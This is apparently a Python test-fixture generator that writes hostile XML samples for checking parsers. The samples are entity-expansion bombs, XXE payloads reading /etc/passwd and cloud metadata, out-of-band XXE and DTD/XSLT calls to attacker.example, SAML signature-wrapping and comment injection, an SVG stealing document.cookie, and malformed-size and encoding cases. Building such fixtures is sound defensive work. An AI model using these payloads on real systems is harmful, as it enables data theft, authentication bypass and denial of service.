#!/usr/bin/env python3
"""Generate hostile XML samples (our own, written from the public descriptions of these attack classes).
usage: gen_malicious.py OUT_DIR
Every file is small on disk; the dangerous ones would expand or recurse into gigabytes in a naive parser."""
import os, sys

def w(d, name, data):
    mode = 'wb' if isinstance(data, bytes) else 'w'
    with open(os.path.join(d, name), mode) as f: f.write(data)

def main(d):
    os.makedirs(d, exist_ok=True)
    # --- entity expansion
    lol = ['<!ENTITY lol0 "lol">'] + ['<!ENTITY lol%d "%s">' % (i, '&lol%d;' % (i - 1) * 10) for i in range(1, 10)]
    w(d, 'billion_laughs.xml', '<?xml version="1.0"?>\n<!DOCTYPE lolz [\n%s\n]>\n<lolz>&lol9;</lolz>\n' % '\n'.join(lol))
    w(d, 'billion_laughs_small.xml', '<?xml version="1.0"?>\n<!DOCTYPE lolz [\n%s\n]>\n<lolz>&lol4;</lolz>\n' % '\n'.join(lol))  # benign: 10^4 * 3 bytes
    big = 'A' * 50000
    w(d, 'quadratic_blowup.xml', '<?xml version="1.0"?>\n<!DOCTYPE b [<!ENTITY a "%s">]>\n<b>%s</b>\n' % (big, '&a;' * 50000))
    w(d, 'recursive_entity.xml', '<?xml version="1.0"?>\n<!DOCTYPE r [<!ENTITY a "&b;"><!ENTITY b "&a;">]>\n<r>&a;</r>\n')
    w(d, 'self_recursive_entity.xml', '<!DOCTYPE r [<!ENTITY a "x&a;y">]><r>&a;</r>')
    w(d, 'entity_in_attribute_bomb.xml', '<!DOCTYPE r [%s]>\n<r a="&lol9;"/>' % ''.join(lol))
    w(d, 'parameter_entity_bomb.xml', '<!DOCTYPE r [<!ENTITY %% p0 "0123456789">%s %%p9;]><r/>' % ''.join('<!ENTITY %% p%d "%s">' % (i, '%%p%d;' % (i - 1) * 10) for i in range(1, 10)))
    # --- XXE
    w(d, 'xxe_file.xml', '<?xml version="1.0"?>\n<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>\n<foo>&xxe;</foo>\n')
    w(d, 'xxe_http.xml', '<?xml version="1.0"?>\n<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>\n<foo>&xxe;</foo>\n')
    w(d, 'xxe_php_filter.xml', '<?xml version="1.0"?>\n<!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]>\n<foo>&xxe;</foo>\n')
    w(d, 'xxe_param_oob.xml', '<?xml version="1.0"?>\n<!DOCTYPE foo [<!ENTITY % ext SYSTEM "http://attacker.example/evil.dtd">%ext;%send;]>\n<foo>x</foo>\n')
    w(d, 'xxe_error_based.xml', '<?xml version="1.0"?>\n<!DOCTYPE foo [<!ENTITY % file SYSTEM "file:///etc/passwd"><!ENTITY % eval "<!ENTITY &#x25; error SYSTEM \'file:///nonexistent/%file;\'>">%eval;%error;]>\n<foo/>\n')
    w(d, 'external_dtd.xml', '<?xml version="1.0"?>\n<!DOCTYPE foo SYSTEM "http://attacker.example/foo.dtd">\n<foo/>\n')
    w(d, 'xinclude.xml', '<?xml version="1.0"?>\n<doc xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></doc>\n')
    w(d, 'xslt_document.xml', '<?xml version="1.0"?>\n<?xml-stylesheet type="text/xsl" href="http://attacker.example/x.xsl"?>\n<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:template match="/"><xsl:value-of select="document(\'/etc/passwd\')"/></xsl:template></xsl:stylesheet>\n')
    # --- size and shape
    w(d, 'deep_nesting.xml', '<a>' * 100000 + '</a>' * 100000)
    w(d, 'deep_nesting_unclosed.xml', '<a>' * 1000000)
    w(d, 'many_attributes.xml', '<a ' + ' '.join('k%d="v"' % i for i in range(200000)) + '/>')
    w(d, 'many_ns_decls.xml', '<a ' + ' '.join('xmlns:p%d="urn:x%d"' % (i, i) for i in range(50000)) + '/>')
    w(d, 'huge_attribute_value.xml', '<a v="' + 'x' * 30_000_000 + '"/>')
    w(d, 'huge_name.xml', '<' + 'n' * 5_000_000 + '/>')
    w(d, 'unterminated_comment.xml', '<a><!-- ' + 'x' * 20_000_000)
    w(d, 'many_elements_one_line.xml', '<a>' + '<b/>' * 500000 + '</a>')
    w(d, 'dup_attrs_dense.xml', '<a>' + ''.join('<b ' + ' '.join('k%d="1"' % i for i in range(900)) + '/>' for _ in range(300)) + '</a>')
    w(d, 'attlist_default_flood.xml', '<!DOCTYPE a [<!ATTLIST b %s>]><a>%s</a>' % (' '.join('k%d CDATA "v"' % i for i in range(3000)), '<b/>' * 1000))
    w(d, 'content_model_nesting.xml', '<!DOCTYPE a [<!ELEMENT a %sb%s>]><a/>' % ('(' * 100000, ')' * 100000))
    w(d, 'conditional_section_nesting.xml', '<!DOCTYPE a SYSTEM "x.dtd"><a/>')
    # --- encodings and bytes
    w(d, 'invalid_utf8.xml', b'<a>\xff\xfe\xc0\xaf</a>')
    w(d, 'nul_byte.xml', b'<a>\x00</a>')
    w(d, 'utf16_odd.xml', b'\xff\xfe<\x00a\x00>\x00')
    w(d, 'utf16_lone_surrogate.xml', b'\xff\xfe<\x00a\x00>\x00\x00\xd8<\x00/\x00a\x00>\x00')
    w(d, 'unknown_encoding.xml', '<?xml version="1.0" encoding="x-weird"?><a/>')
    w(d, 'bom_only.xml', b'\xef\xbb\xbf')
    w(d, 'empty.xml', b'')
    # --- application-level attacks
    w(d, 'saml_wrapping.xml', '''<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" xmlns:ds="http://www.w3.org/2000/09/xmldsig#" ID="resp1">
  <saml:Assertion ID="evil1"><saml:Subject><saml:NameID>admin@victim.example</saml:NameID></saml:Subject></saml:Assertion>
  <saml:Assertion ID="good1">
    <ds:Signature><ds:SignedInfo><ds:Reference URI="#good1"/></ds:SignedInfo></ds:Signature>
    <saml:Subject><saml:NameID>user@victim.example</saml:NameID></saml:Subject>
  </saml:Assertion>
  <saml:Assertion ID="good1"><saml:Subject><saml:NameID>attacker@evil.example</saml:NameID></saml:Subject></saml:Assertion>
</samlp:Response>''')
    w(d, 'saml_signature_outside.xml', '''<r xmlns:ds="http://www.w3.org/2000/09/xmldsig#"><a ID="x1">signed</a><b ID="b1"><ds:Signature><ds:SignedInfo><ds:Reference URI="#x1"/></ds:SignedInfo></ds:Signature>unsigned</b><a ID="x2">other</a></r>''')
    w(d, 'saml_comment_injection.xml', '<saml:NameID xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">user@victim.example<!---->.evil.example</saml:NameID>')
    w(d, 'svg_script.svg', '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><script>alert(document.cookie)</script><a xmlns:xlink="http://www.w3.org/1999/xlink" xlink:href="javascript:alert(1)"><text>x</text></a></svg>')
    w(d, 'clean_rss.xml', '<?xml version="1.0"?><rss version="2.0"><channel><title>t</title><item><title>a &amp; b</title><link>http://example.com/</link></item></channel></rss>')
    w(d, 'clean_svg.svg', '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><rect width="10" height="10" fill="red"/></svg>')

if __name__ == '__main__':
    if len(sys.argv) != 2: print(__doc__); sys.exit(2)
    main(sys.argv[1])
